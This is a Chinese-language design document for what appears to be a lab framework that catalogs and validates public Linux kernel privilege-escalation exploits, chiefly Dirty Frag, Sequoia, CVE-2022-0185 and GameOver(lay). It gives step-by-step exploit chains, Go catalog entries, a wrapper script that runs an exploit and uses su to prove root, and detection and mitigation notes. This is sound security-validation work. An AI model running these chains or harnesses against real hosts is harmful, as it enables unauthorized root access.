| 比利时 CCB、INCIBE、GovCERT.HK 等 | 国家级预警（二级） | 底稿 §9.2 有列；传播面证据 |

- 成熟度：**高**（完整 write-up + 可复现 exploit + 多国预警）。
- 类型：LPE；容器逃逸原语（跨容器 page cache 共享）。非远程、非 VM 逃逸。

#### 3.6.5 典型利用链与副作用

- 43284 链（简化）：`unshare(CLONE_NEWUSER|CLONE_NEWNET)` → 映射 uid/gid → `lo` up → 一次注册 48 个 SA（每个独立 SPI、`seq_hi` = 目标 4 字节）→ 每次：`vmsplice(24B ESP 头)` + `splice(file @ i*4, 16B)` 进 pipe → `splice(pipe → UDP socket @127.0.0.1:4500)` → 回环收包进 `xfrm4_udp_encap_rcv` → `esp_input` → `skip_cow` 分支 → `crypto_authenc_esn_decrypt` 的 4 字节 STORE → `/usr/bin/su` page cache 的第 i 个 4 字节被写 → 48 次后拼出 192 字节 ELF → 父进程 `execve("/usr/bin/su")` → root shell。
- 43500 链（简化）：`mmap`/`pread` `/etc/passwd` 取 4/6/8 偏移密文 → 用户态暴力 K → `add_key("rxrpc", …)` 三次 → UDP 假服务器发伪造 `CHALLENGE` → 客户端（AF_RXRPC）建立 rxkad 上下文 → 伪造 DATA 包（28B 头 + 8B `/etc/passwd` 页 via vmsplice+2×splice）→ `rxrpc_verify_data → rxkad_verify_packet_1` 的 8 字节 STORE（三次、last-write-wins 得 `root::0:0:…`）→ `su -` → PAM nullok → root。
- **panic**：公开 write-up 未报告 panic/竞态；两条都是确定性 STORE（43284 的 SA 注册/路由若配置错可能失败但不崩内核）。**风险低于 23111**；`RiskOfCrash=false`（若把握不足可填 true，由运维决定）。
- **文件系统**：page cache 被改（磁盘不变），`drop_caches`/重启即恢复；无 inode 元数据破坏。
- **副作用**：同一启动周期内 `/usr/bin/su` 行为变成 root shell（43284 成功后）或 root 口令为空（43500 成功后）；这是显眼的、可被检测的状态。
- **需重试**：43284 无竞态、无需重试；43500 需要用户态暴力 K（~1s 量级，确定性）。userns 被禁时自动回退 43500。

#### 3.6.6 Atomic-Lab 接入

**(a) catalog：两条 Entry（同一 harness 资产，两个文件名）**

```go
{
    ID: "CVE-2026-43284", CVE: "CVE-2026-43284",
    Name: "Dirty Frag (1/2): xfrm ESP-in-UDP in-place decrypt on splice-pinned frag → page-cache 4-byte write", Year: 2026,
    Component: "Linux kernel xfrm ESP (esp4/esp6) + MSG_SPLICE_PAGES", Category: "kernel-lpe",
    Affected:      "Introduced ~4.11; fixed by f4c50a4034e6 in 5.10.255/5.15.206/6.1.172/6.6.138/6.12.87/6.18.28/7.0.5/7.1 (kernel.org CVE mbox; vendor backports differ)",
    Preconditions: "Local unprivileged user + unprivileged user namespace (CAP_NET_ADMIN in new netns to register XFRM SA); CONFIG_XFRM_USER + CONFIG_INET_ESP or CONFIG_INET6_ESP; loopback ESP-in-UDP; kernel not yet fixed; public PoC is x86-64",
    Confidence:    "high", LocalPrivesc: true, LabOnly: true,
    Sources: []string{
        "https://github.com/V4bel/dirtyfrag",
        "https://kb.cert.org/vuls/id/980487",
        "https://git.kernel.org/pub/scm/linux/security/vulns.git/plain/cve/published/2026/CVE-2026-43284.mbox",
        "https://www.tenable.com/blog/dirty-frag-cve-2026-43284-cve-2026-43500-frequently-asked-questions-linux-kernel-lpe",
    },
    Arch: []string{"amd64"},
    KernelMin: "4.11",
    KernelFixed: []string{"5.10.255", "5.15.206", "6.1.172", "6.6.138", "6.12.87", "6.18.28", "7.0.5", "7.1"},
    RequiredConfig:        []string{"CONFIG_XFRM_USER", "CONFIG_USER_NS"},
    RequiredConfigAnyOf:   []string{"CONFIG_INET_ESP", "CONFIG_INET6_ESP"}, // 新增字段（§2.1）
    RequiredFeatures:      []string{"unprivileged_userns"},                 // 修正后含 apparmor 判定
    TestedDistros:         []string{"ubuntu 24.04", "debian 12", "rhel 10.1"},
    DistroFixes:           map[string][]string{ /* 按发行版公告填 */ },
    SideEffects: []string{
        "rewrites page cache of /usr/bin/su (first 192 bytes) with a static root-shell ELF; on-disk file unchanged; survives until reboot or drop_caches",
        "requires a user namespace to obtain CAP_NET_ADMIN; on hosts with kernel.apparmor_restrict_unprivileged_userns=1 the ESP variant fails with EPERM (rxrpc variant may still work)",
        "CopyFail mitigation (disabling algif_aead) does NOT mitigate Dirty Frag; deterministic, no race, no panic reported",
        "shared page cache makes this a container-escape primitive to host root; not a VM escape",
    },
    Reliability: "high", RiskOfCrash: false, NeedsReboot: true, HarnessTimeoutSec: 120,
},
{
    ID: "CVE-2026-43500", CVE: "CVE-2026-43500",
    Name: "Dirty Frag (2/2): RxRPC rxkad in-place pcbc(fcrypt) decrypt on splice-pinned frag → page-cache 8-byte write", Year: 2026,
    Component: "Linux kernel rxrpc (rxkad_verify_packet_1) + splice", Category: "kernel-lpe",
    Affected:      "Introduced ~5.3; fixed by aa54b1d27fe0 in 6.1.194/6.6.140/6.12.88/6.18.29/7.0.6/7.1 (kernel.org CVE mbox; vendor backports differ)",
    Preconditions: "Local unprivileged user; CONFIG_AF_RXRPC (+rxkad) with rxrpc.ko built/loadable (Ubuntu ships and loads it; RHEL 10.1 does not ship it); CONFIG_KEYS; CONFIG_CRYPTO_FCRYPT; no user namespace required; AF_ALG skcipher (CONFIG_CRYPTO_USER_API_SKCIPHER) only needed for the public PoC's checksum computation",
    Confidence:    "high", LocalPrivesc: true, LabOnly: true,
    Sources: []string{
        "https://github.com/V4bel/dirtyfrag",
        "https://kb.cert.org/vuls/id/980487",
        "https://git.kernel.org/pub/scm/linux/security/vulns.git/plain/cve/published/2026/CVE-2026-43500.mbox",
    },
    Arch: []string{"amd64"},
    KernelMin: "5.3",
    KernelFixed: []string{"6.1.194", "6.6.140", "6.12.88", "6.18.29", "7.0.6", "7.1"},
    RequiredConfig:   []string{"CONFIG_AF_RXRPC", "CONFIG_KEYS", "CONFIG_CRYPTO_FCRYPT"},
    RequiredFeatures: []string{"rxrpc_available"},
    TestedDistros:    []string{"ubuntu 24.04", "debian 12"},
    DistroFixes:      map[string][]string{ /* 按发行版公告填 */ },
    SideEffects: []string{
        "rewrites page cache of /etc/passwd line 1 into an empty-password root entry shape (three overlapping 8-byte stores); on-disk file unchanged; survives until reboot or drop_caches",
        "requires the rxrpc kernel module to be present; public write-up: Ubuntu loads it by default, RHEL 10.1 does not ship rxrpc.ko",
        "public PoC needs pam_unix nullok for su to accept the empty password field; deterministic, no race, no panic reported",
    },
    Reliability: "high", RiskOfCrash: false, NeedsReboot: true, HarnessTimeoutSec: 120,
},
```

`supportFor`：两条都给 `"external harness PrivescHarnessDir/CVE-2026-43284 (combined Dirty Frag chain binary; copy same wrapper to CVE-2026-43500); deterministic page-cache write; reboot after run"`。

> **Dirty Frag 的"两条 Entry + 一份链式二进制"落地细节**：`resolvePrivescCVE` 只按 `e.CVE`/`e.ID` 精确匹配、不会把 43284 的请求路由到 43500。因此运维需把同一个 wrapper 以两个文件名各放一份（`CVE-2026-43284`、`CVE-2026-43500`），或在 `Entry` 加 `Aliases []string` 并让 `resolvePrivescCVE` 也匹配别名（更干净，工作量 0.1 人日）。推荐后者；本文设计以"两个文件名"为最小可行路径。

**(b) 门控需要检测的主机事实**

| 事实 | 键 | 43284 | 43500 |
|---|---|---|---|
| `CONFIG_XFRM_USER` | `Configs` | 必需 | — |
| `CONFIG_INET_ESP` / `CONFIG_INET6_ESP` | `Configs`（AnyOf） | 至少一个 | — |
| `CONFIG_USER_NS` + userns 可用 | `Configs` + `Features["unprivileged_userns"]` | 必需（含 apparmor 修正） | — |
| `CONFIG_AF_RXRPC` | `Configs` | — | 必需 |
| `rxrpc_available`（已加载/内建/modules.dep 命中） | `Features` 新增 | — | 必需；缺失→unknown 或 ineligible（若确认未编入） |
| `CONFIG_KEYS` / `CONFIG_CRYPTO_FCRYPT` | `Configs` | — | 必需（读不到→unknown） |
| 内核基线/修复 | `KernelBase` + `KernelFixed`/`DistroFixes` | 同左 | 同左 |

**(c) harness：一个链式 wrapper（调用 V4bel 公开 EXP），两份文件名**

```sh
#!/bin/sh
# Dirty Frag (CVE-2026-43284 + CVE-2026-43500) Atomic-Lab harness wrapper。
# 公开 EXP 内部自己按 ESP → rxrpc 顺序回退；本 wrapper 只负责调用、限时与取证。
set -u
DIR=$(CDPATH= cd -- "$(dirname -- "$0")" && pwd)
CVE="CVE-2026-43284"
NONCE="${ATOMIC_LAB_RUN_NONCE:-manual}"
PROOF="${ATOMIC_LAB_PROOF_DIR:-/tmp}/pwned-$NONCE"
rm -f "$PROOF" 2>/dev/null || true

BIN="$DIR/CVE-2026-43284.d/dirtyfrag"
[ -x "$BIN" ] || { echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"missing_public_poc\"}"; exit 2; }

# 1) 运行链式 EXP；它自己会 forkpty()+execve("/usr/bin/su") 起 root shell，可能不会自行退出。
#    用 timeout 兜住（coreutils），stdin 置空，stdout/stderr 丢弃；真正的取证在下一步由 wrapper 自己做。
timeout 90s "$BIN" </dev/null >/dev/null 2>&1 || true

# 2) 自证：EXP 成功后 /usr/bin/su 的 page cache 已被改写（43284）或 /etc/passwd 第 1 行已是空口令形态（43500）。
#    两种情况下直接调用 su 都会得到 euid 0；把取证命令经 stdin 喂进去。
printf 'id -u > %s\nid >> %s\nexit\n' "$PROOF" "$PROOF" | su - >/dev/null 2>&1 || true
if [ ! -f "$PROOF" ]; then
  # 43500 回退路径：空口令字段时 su 可能先要一个空行
  printf '\nid -u > %s\nid >> %s\nexit\n' "$PROOF" "$PROOF" | su - >/dev/null 2>&1 || true
fi

if [ "$(stat -c %u "$PROOF" 2>/dev/null || echo -1)" = "0" ] && grep -q 'uid=0(root)' "$PROOF" 2>/dev/null; then
  echo "ATOMIC_LAB_PWNED $CVE uid=0(root)"
  echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":true,\"uid\":0,\"marker\":\"$PROOF\",\"variant\":\"esp_or_rxrpc\",\"reboot_required\":true}"
  exit 0
fi
echo "ATOMIC_LAB_RESULT {\"cve\":\"$CVE\",\"root\":false,\"reason\":\"su_did_not_yield_root\"}"
exit 3
```

- 说明：① 公开 EXP 的收尾是 `forkpty()+execve("/usr/bin/su")`，其 root shell 绑在它自建的 PTY 上，**从父进程 stdin 喂不进去**，所以 wrapper 不与它的 shell 交互，而是在 EXP 完成后**自己**再调用一次 `su`（此时 `su` 已是 root 版 / 口令为空）来写 marker；② `timeout 90s` 兜住 EXP 不退出；若所选 EXP 版本会自行退出，这行照样安全；③ `su -` 的具体参数（是否需要 `-`、PAM 会话）按靶场实测微调；④ 43500 单独验证时把 `CVE` 设为 `CVE-2026-43500` 并只跑 rxrpc 变体（如 EXP 提供参数）；⑤ 退出码 2/3/0 语义同 §2.3 D。
- 需要先实现 `HarnessTimeoutSec`（120s）——否则框架 60s 会先杀掉 wrapper。

**(d) 候选**：`dirtyfrag_esp_2026_43284`、`dirtyfrag_rxrpc_2026_43500`（tasks.go 新增）。

**(e) payload**：`{"cve":"CVE-2026-43284"}`（跑链式）或 `{"cve":"CVE-2026-43500"}`（同一二进制，报告里注明是链式验证）。

**(f) 预期返回**：`ok`、`exit_code:0`、output 含 `ATOMIC_LAB_PWNED CVE-2026-43284 uid=0(root)` + `ATOMIC_LAB_RESULT {...}`；耗时 10–100s。门控：Ubuntu 24.04 `6.17.0-23`（若 config 可读）：`CONFIG_XFRM_USER/INET_ESP` 为真、userns 视 apparmor 旋钮而定；若旋钮=1 则 43284 变体门控 ineligible，但 43500 的 `rxrpc_available` 为真 → 43500 条目 eligible/unknown，链式仍可成功——**报告里要写明实际生效的是哪一个变体**（可在 output 里由 wrapper 打印 `variant`）。

#### 3.6.7 隔离靶场镜像

| 镜像 | 内核（修复前） | 适用变体 | 备注 |
|---|---|---|---|
| **Ubuntu 24.04.4（快照）** | `6.17.0-23`（被点名）或 24.04 的 6.8.0-101 | 43284（userns 允许时）+ 43500（rxrpc 默认加载） | 链式主靶场；同时验证 userns/AppArmor 对 ESP 变体的影响 |
| **RHEL 10.1（快照）** | `6.12.0-124.45.1.el10_1`（CopyFail 实测；DirtyFrag 点名 RHEL 10.1） | 仅 43284（若 userns 允许） | rxrpc 不随附 → 43500 变体应报 2 → 验证"模块不存在"分支 |
| Debian 12（快照） | `6.1.0-xx`（< 6.1.172 / 6.1.194） | 两者均可（若 rxrpc.ko 存在） | 验证 Debian 包版本内核门控 |
| openSUSE Tumbleweed / Fedora 44 / CentOS Stream 10 / AlmaLinux 10 | `7.0.2-1` 等点名版本 | 43284 为主 | 滚动发行版快照成本高，可选 |
| 阴性对照 A | 任一已含 `f4c50a4034e6` / `aa54b1d27fe0` 的内核 | — | 应失败；门控 ineligible |
| 阴性对照 B | Ubuntu 24.04 保持 `apparmor_restrict_unprivileged_userns=1` 且 EXP 只用 ESP 变体 | 43284 | 验证 userns 被 AppArmor 拦 → EPERM → 门控 ineligible |
| 阴性对照 C | 仅做 CopyFail 缓解（禁 `algif_aead`）的受影响内核 | 43284/43500 | 应**仍然成功** → 证明两种缓解不通用 |

快照：每次运行前；运行后 `reboot`（page cache 复位）或回滚；Host-only 即可（回环触发）。

#### 3.6.8 验证步骤与预期成功信号

1. 只读：`uname -r`；`lsmod | grep -E 'esp4|esp6|rxrpc|xfrm_user|authenc'`；`modprobe -n esp4` / `modprobe -n rxrpc`（`-n` 只演练不加载）看模块是否存在；`test -f /lib/modules/$(uname -r)/kernel/net/rxrpc/rxrpc.ko*`；`cat /proc/sys/kernel/apparmor_restrict_unprivileged_userns`；`cat /proc/sys/kernel/unprivileged_userns_clone`；`grep -E 'XFRM_USER|INET_ESP|INET6_ESP|AF_RXRPC|CRYPTO_FCRYPT|KEYS' /boot/config-$(uname -r)`。
2. `local_privesc_check` → 候选 `dirtyfrag_esp_2026_43284` / `dirtyfrag_rxrpc_2026_43500` 的 verdict（§3.6.6 b 的键）。
3. 快照；`local_privesc_run {"cve":"CVE-2026-43284"}`（wrapper 已按链式）：
   - 成功信号：output 含 `ATOMIC_LAB_PWNED CVE-2026-43284 uid=0(root)`；marker 属主 0；`id` 输出 `uid=0(root) gid=0(root) ...`；
   - 旁证（root 视角）：`sha256sum /usr/bin/su` 与 `dpkg -V sudo`/包记录不一致（page cache 被改）；`getent passwd root` 第 1 行形态（若走 rxrpc 变体）；`echo 3 > /proc/sys/vm/drop_caches` 后两者恢复 → 证明"仅 page cache"。
4. 单独验证 43500：在 RHEL 10.1 上应失败（无 rxrpc），在 Ubuntu 上禁用 userns（`apparmor_restrict_unprivileged_userns=1`）应仍成功。
5. 阴性对照：已修内核 / 仅禁 `algif_aead`（应仍成功，验证缓解不通用）/ 仅 ESP 且 userns 被禁（应失败）。
6. 重启/回滚。

#### 3.6.9 检测与缓解

- 检测：
  - 资产：内核版本与 `f4c50a4034e6`/`aa54b1d27fe0` 回移状态；模块存在性（`esp4/esp6/xfrm_user/rxrpc`）。
  - 运行时：非特权进程 `unshare(CLONE_NEWUSER|CLONE_NEWNET)` 后立刻向 `NETLINK_XFRM` 注册 SA（eBPF/auditd 对 `xfrm_user` netlink 的审计）；`socket(AF_RXRPC)` 非特权创建；`add_key("rxrpc", …)`；`splice()` 到 UDP/AF_RXRPC socket；短时间内大量 `splice` 目标文件（`/usr/bin/su`、`/etc/passwd`）。
  - 完整性：page cache vs 磁盘不一致（`drop_caches` 后 `debsums -c`/`rpm -Va` 恢复）；`/usr/bin/su` 与 `/etc/passwd` 的运行时内容异常（su 无口令进 root、`getent passwd root` 的 passwd 字段为空）。
- 缓解（CERT VU#980487 的 workaround + 上游）：
  - `printf 'install esp4 /bin/false\ninstall esp6 /bin/false\ninstall rxrpc /bin/false\n' > /etc/modprobe.d/dirtyfrag.conf; rmmod esp4 esp6 rxrpc 2>/dev/null; echo 3 > /proc/sys/vm/drop_caches`（模块可卸载时；注意 drop_caches 会清掉被污染的 page cache，但不清除已被利用的 root 进程）；
  - 模块内建时：内核命令行 `initcall_blacklist=esp4,esp6,rxrpc` 并重启；
  - 容器：seccomp 拒绝 `AF_ALG`（38）与 `AF_RXRPC`（33）socket；AppArmor 对应规则；eBPF；
  - 升级内核（含两 commit 的发行版公告）；**不要**把 CopyFail 的 `algif_aead` 黑名单当作 Dirty Frag 的缓解。
  - 附带：减少非特权 userns（`kernel.unprivileged_userns_clone=0`、`apparmor_restrict_unprivileged_userns=1`）可阻断 ESP 变体，但**不能**阻断 rxrpc 变体。

---

## 4. P1 补充简表（三条主题 / 四个 CVE + 32462 备注）

> P1 不做逐条深度设计，只给"够开工"的元数据草案与要点；正式实现时按 §2 的通用底座复用。

### 4.1 CVE-2021-33909 — Sequoia（`fs/seq_file.c` 整数转换 → 越界写）

| 维度 | 内容 |
|---|---|
| 组件/根因 | 内核 `fs/seq_file.c`（mountinfo 等 `seq_file` 路径的 size_t→int 转换缺陷）→ 在 `seq_file` 缓冲区上越界写；Qualys 2021-07-20 披露 |
| 上游受影响 | 约 `3.16` – `5.13.3`；上游修于 `5.13.4`（Qualys：2015 年引入；底稿口径）。发行版回移见各公告 |
| 利用前提 | 本地用户；**unprivileged userns**（`unshare -Urm` 类，取得 mount namespace）；需创建**超长路径**（公开 exploit 用 >1MiB 的深目录树，落在 `/tmp` 下的用户可写目录）；无特殊驱动 |
| 公开 PoC 与成熟度 | Qualys advisory + `exploit.c`（原始研究）；`xsec/CVE-2021-33909`（`exploit.c`，2021-07-20）、`Liang2580/CVE-2021-33909`（镜像/复现）；CERT-EU 2021-040。成熟度**高**；LPE（userns 内触发，非容器逃逸专用） |
| 利用链与副作用 | 构造超长路径 → 读 `/proc/self/mountinfo` 触发 `seq_file` 溢出 → 堆 OOB 写 → 改 cred/`modprobe_path` 类提权。失败可能 panic（堆破坏）；在 `/tmp` 建大量深目录（自行清理）；`RiskOfCrash=true`、`NeedsReboot=true`、`Reliability=medium` |
| catalog 草案 | `Arch:["amd64"]`；`KernelMin:"3.16"`、`KernelMax:"5.13.3"`、`KernelFixed:["5.13.4"]`；`RequiredConfig:["CONFIG_USER_NS"]`；`RequiredFeatures:["unprivileged_userns"]`；`TestedDistros:["ubuntu 20.04","debian 11"]`；`DistroFixes` 按 USN/DSA 填；`Sources`: Qualys advisory `https://www.qualys.com/2021/07/20/cve-2021-33909/sequoia-local-privilege-escalation.txt`、Debian tracker `https://security-tracker.debian.org/tracker/CVE-2021-33909`、CERT-EU 2021-040 |
| 门控新事实 | 无（`CONFIG_USER_NS`、`unprivileged_userns` 已有） |
| harness | 外部 `PrivescHarnessDir/CVE-2021-33909`：wrapper 驱动公开 exploit 的 root shell → 写 root 属主 marker；`HarnessTimeoutSec=120`（需先实现，见 §2.3 E） |
| 靶场镜像 | Ubuntu 20.04（`5.4.0-x` 或 5.8）、Ubuntu 21.04（5.11）、Debian 11（5.10）任一修复前快照；阴性对照：`5.13.4+` / Ubuntu 修复后的 5.4/5.11 回移内核 |
| 验证与成功信号 | 门控 eligible（userns 真）→ 运行 → output 含 `uid=0(root)` + marker 属主 0；失败时查 `dmesg` KASAN |
| 检测/缓解 | 审计非特权 userns + 读 mountinfo + 短时间内创建超深目录；升级内核（5.13.4 / 发行版回移）；禁非特权 userns；容器 seccomp 禁 unshare |
| 备注 | 新内核已修复，价值随镜像老化；工作量 ~2 人日、风险中 |

### 4.2 CVE-2022-0185 — fs_context `legacy_parse_param` 堆溢出

| 维度 | 内容 |
|---|---|
| 组件/根因 | 内核 `fs/fs_context.c` 的 `legacy_parse_param()`：整数下溢导致堆缓冲区越界写（"legacy filesystem context"） |
| 上游受影响 | `5.1` – `5.16.1`；修于 `5.16.2`（稳定分支回移见发行版）。底稿口径 |
| 利用前提 | 本地用户；**unprivileged userns** 以获得 userns 内 `CAP_SYS_ADMIN`；用新 mount API（`fsopen()`/`fsconfig()`）操作 **legacy 文件系统**（如 ext4）；公开 EXP 用 `msg_msg` 喷堆，成功率依内核构建/堆布局；`CONFIG_USER_NS` |
| 公开 PoC 与成熟度 | `Crusaders-of-Rust/CVE-2022-0185`（两个变体：带 FUSE、无 FUSE；把 `/bin/bash` 变 suid 作为收尾；需按目标调 `single_start`/`modprobe_path` 等偏移，适用于 Ubuntu ≥5.7 的多内核）；Will's Root 分析（`https://www.willsroot.io/2022/01/cve-2022-0185.html`）。成熟度**高**；LPE |
| 利用链与副作用 | `fsconfig(fd, FSCONFIG_SET_STRING, …)` 传超长参数 → 下溢 → 堆 OOB → `msg_msg` 喷堆 → 覆盖 `modprobe_path` → 触发执行自定义脚本（改 suid）。失败可能 panic；成功后 `modprobe_path` 被改写需重启恢复；`CONFIG_STATIC_USERMODEHELPER` 存在时该收尾路径失效。`RiskOfCrash=true`、`NeedsReboot=true`、`Reliability=medium` |
| catalog 草案 | `Arch:["amd64"]`；`KernelMin:"5.1"`、`KernelMax:"5.16.1"`、`KernelFixed:["5.16.2"]`；`RequiredConfig:["CONFIG_USER_NS"]`；`ExcludedConfig:["CONFIG_STATIC_USERMODEHELPER"]`；`RequiredFeatures:["unprivileged_userns"]`；`TestedDistros:["ubuntu 21.10","ubuntu 22.04","debian 11"]`；`DistroFixes` 按公告；`Sources`: `https://nvd.nist.gov/vuln/detail/CVE-2022-0185`、Debian tracker、Crusaders-of-Rust 仓库 |
| 门控新事实 | 可选：`CONFIG_STATIC_USERMODEHELPER` 已在 `probedConfigs`（`currenthost_linux.go:33`）可直接用 |
| harness | 外部 wrapper + `Crusaders-of-Rust` 公开 EXP；`HarnessTimeoutSec=120` |
| 靶场镜像 | Ubuntu 21.10（5.13）、Ubuntu 22.04 GA（`5.15.0-25` 前后）、Debian 11（5.10）修复前快照；阴性对照：`5.16.2+` / 发行版修复内核 |
| 验证与成功信号 | 门控 eligible → 运行 → marker 属主 0；成功后检查 `modprobe_path`（`/proc/sys/kernel/modprobe`）是否被改，重启/回滚后恢复 |
| 检测/缓解 | 审计非特权进程调用 `fsopen`/`fsconfig`（seccomp 可禁）；KASAN；`modprobe_path` 监控；升级内核；禁非特权 userns；`CONFIG_STATIC_USERMODEHELPER` 纵深 |
| 备注 | 工作量 ~2 人日、风险中；与 33909 共用 userns 门控 |

### 4.3 CVE-2023-2640 + CVE-2023-32629 — GameOver(lay)（Ubuntu OverlayFS SAUCE 双重缺陷）

| 维度 | 内容 |
|---|---|
| 组件/根因 | Ubuntu 内核 OverlayFS 的 SAUCE 补丁引入的两处权限/能力检查缺陷：CVE-2023-2640（OverlayFS 未正确检查文件 capabilities 的 uid 映射）与 CVE-2023-32629（`ovl_copy_up` 等路径的权限检查缺陷）。**上游主线不受影响**，是 Ubuntu 专属 |
| 受影响版本 | 仅 Ubuntu 带 SAUCE 补丁的受损内核：22.04（5.15 及 6.5 HWE 类）与 23.04（6.2）等；Wiz 2023-07 披露；Ubuntu USN-6250-1（2023-07-25）等修复。**具体修复 ABI 以 USN-6250-1 列表为准（本文不臆造）** |
| 利用前提 | 本地用户；unprivileged userns + OverlayFS（`CONFIG_USER_NS`、`CONFIG_OVERLAY_FS`）；**不需要 FUSE**；公开 PoC 用 overlayfs 的 xattr/`security.capability` 设置构造 root 文件 |
| 公开 PoC 与成熟度 | `g1vi/CVE-2023-2640-CVE-2023-32629`（`exploit.sh`，一条链同时覆盖两个 CVE，直接 root shell）；Wiz 研究博客；Metasploit 模块（Rapid7 PR #19460）。成熟度**高**；LPE |
| 利用链与副作用 | userns + overlayfs 挂载 → 在 upper 层伪造带 capabilities 的文件 → copy-up 后 capability 落到实际文件系统 → 执行带 `cap_setuid` 的文件得到 root。不改系统文件、不 panic；会在用户目录留下 overlay 挂载/文件（需清理或回滚）。`RiskOfCrash=false`、`NeedsReboot=false`（建议快照）、`Reliability=high` |
| catalog 草案 | 两条 Entry（2640、32629），`LocalPrivesc:true`；`Arch:["amd64"]`；**不用** 上游 `KernelMin/Max`（Ubuntu 专属），改用 `TestedDistros:["ubuntu 22.04","ubuntu 23.04"]` + `DistroFixes`（值从 USN-6250-1 抓取，占位） + `KernelMax:"6.5"` 作为粗上界（可选）；`RequiredConfig:["CONFIG_USER_NS","CONFIG_OVERLAY_FS"]`；`RequiredFeatures:["unprivileged_userns"]`；`Sources`: `https://ubuntu.com/security/notices/USN-6250-1`、`https://www.wiz.io/blog/gameover-lay-ubuntu-overlayfs-vulnerability`、`https://github.com/g1vi/CVE-2023-2640-CVE-2023-32629` |
| 门控新事实 | 需要 `DistroID=="ubuntu"` 才会被 `TestedDistros`/`DistroFixes` 正向匹配；非 Ubuntu → unknown（应展示为"不在 tested 集合"） |
| harness | 外部 wrapper：`exploit.sh` 是 shell 脚本（需可执行位 + shebang）；喂 stdin 写 marker；`HarnessTimeoutSec=60` |
| 靶场镜像 | Ubuntu 22.04（`5.15.0-xx`，USN-6250-1 之前）、Ubuntu 23.04（`6.2.0-xx`）；阴性对照：USN-6250-1 修复后的同版本线；Debian 12（主线，应 unknown/ineligible） |
| 验证与成功信号 | 门控 eligible（Ubuntu + userns 真 + 低于修复 ABI）→ 运行 → `uid=0(root)` + marker；`getcap -r /tmp` 可看到测试期间产生的带 cap 文件（运行后清理） |
| 检测/缓解 | 审计非特权 userns + overlayfs 挂载 + 用户可写目录中出现带 `security.capability` 的文件（`getcap -r /tmp /home`）；升级 Ubuntu 内核（USN-6250-1 等）；`kernel.unprivileged_userns_clone=0` 或 AppArmor 限制 userns；`sysctl kernel.apparmor_restrict_unprivileged_userns=1`（24.04+ 默认） |
| 备注 | 工作量 ~1.5 人日、风险低-中；是"发行版专属内核缺陷"门控模式的样板（值得作为 `DistroFixes` 用法示例） |

### 4.4 备注：CVE-2025-32462（`--host`）不列入 P1 实现

- 上游公告：影响 `1.8.8`–`1.9.17`（含），修于 `1.9.17p1`；条件：sudoers 中存在主机字段既非当前主机也非 `ALL` 的规则且用户被列出；利用是 `sudo -h <otherhost> <cmd>` 直接以该规则执行。**与 32463 的根因/前提完全不同**（见 §3.3.1）。
- 因为利用面 100% 取决于 sudoers 写法，且公开 EXP 稀少，建议：只在 catalog 里补一条元数据（`PackageMin:"1.8.8"`、`PackageFixed:["1.9.17p1"]`、`RequiredFeatures:["sudoers_host_scoped_rule"]`（新增 best-effort 探测，读不到→unknown）、`Reliability:"medium"`），不做 harness；P2。
- 底稿把它写成 "< 1.9.17p1" 应更正为 "1.8.8 – 1.9.17（含）"。

---

## 5. 优先级路线图与工作量估算

### 5.1 工作量（人日）与风险

| 阶段/项 | catalog 元数据 | 门控/采集改动 | harness 封装 | 靶场镜像 | 验收/回归 | 合计 | 风险 | 关键依赖 |
|---|---:|---:|---:|---:|---:|---:|---|---|
| 0. 框架底座（超时/env/结构化结果/候选） | — | 1.0 | — | — | 0.5 | **1.5** | 低 | 无；所有内核 harness 的前置 |
| 1. CVE-2021-3156 Baron Samedit | 0.5 | 0.5（`PackageFixedSeries` + `sudo_setuid`） | 0.5 | 0.5 | 0.5 | **2.5** | 低 | 底座（env nonce 可选） |
| 2. CVE-2024-1086 验收 | 0 | 0.25（userns apparmor 修正，可选） | 0.5（wrapper） | 0.5 | 0.5 | **1.75** | 中（panic） | 底座超时+journal |
| 3. CVE-2025-32463 chroot | 0.25（Arch 放宽/supportFor/SideEffects） | 0.5（`sudoers_allows_chroot`） | 0.5 | 0.5 | 0.5 | **2.25** | 低-中 | 底座；靶场策略门 |
| 4. CVE-2026-31431 CopyFail | 0.5 | 0.5（`algif_aead_available` + config） | 0.25 | 0.5 | 0.5 | **2.25** | 低 | 底座超时（60s 够但建议可配） |
| 5. CVE-2026-43284 / 43500 Dirty Frag | 1.0（两条 + `RequiredConfigAnyOf` + 别名） | 0.5–1.0（esp/rxrpc/keys 探测） | 0.75 | 1.0 | 1.0 | **4.3–4.8** | 中 | 底座超时；`RequiredConfigAnyOf`；镜像多 |
| 6. CVE-2026-23111 catchall UAF | 0.5 | 1.0（`KernelBranches` + `KernelBase` + IBT/RANDOM_KMALLOC 探测） | 1.0（check 模式 + 轮询 + 兜底） | 1.0（Debian 6.12.5 + Ubuntu 6.8） | 1.0 | **4.5** | 高 | 底座 300s 超时；`KernelBase`；per-build offsets |
| P1-a CVE-2021-33909 | 0.25 | 0 | 0.5 | 0.5 | 0.75 | **2.0** | 中 | 底座超时 |
| P1-b CVE-2022-0185 | 0.25 | 0 | 0.5 | 0.5 | 0.75 | **2.0** | 中 | 底座超时 |
| P1-c GameOver(lay) ×2 | 0.5 | 0 | 0.5 | 0.5 | 0.5 | **2.0** | 低-中 | 无（只需 USN 数据） |
| **P0 合计** | | | | | | **≈ 19.3 人日**（含底座 1.5） | | |
| **P0 + P1 合计** | | | | | | **≈ 25.3 人日** | | |

> 说明：人日按"熟悉 Go 仓库的工程师 + 已可用的公开 PoC 二进制"估算，**不含**取得/编译 PoC、逐条复核发行版公告、等待镜像构建与快照的时间；23111 的偏移移植若需自行重算，另加 1–2 人日且可能需要内核调试能力。风险"高"指：可能 panic、公开 EXP 绑定构建、验收可能反复。

### 5.2 推荐路线（按依赖与收益排序）

| 顺序 | 内容 | 产出 | 为什么这个顺序 |
|---:|---|---|---|
| 0 | 底座 1.5d：`HarnessTimeoutSec` + env nonce/proof dir + `ATOMIC_LAB_RESULT` 解析 + tasks.go 四个新候选 + AppArmor userns 修正 | 框架可承载内核 harness | 0.5 天内能做完；不做它，1086/23111/DirtyFrag 都会卡在 60s 或拿不到证明 |
| 1 | **CVE-2021-3156（2.5d）** | 第一条"catalog→check eligible→run ok→root marker"端到端用户态 LPE | 风险最低、影响面最大、候选已存在；同时验证 `PackageFixedSeries` 新门控 |
| 2 | **CVE-2024-1086 验收（1.75d）** | 第一条内核 LPE 验收；暴露 panic/结果丢失的真实表现 | 零 catalog 改动；把"panic 后如何取证"变成团队共识 |
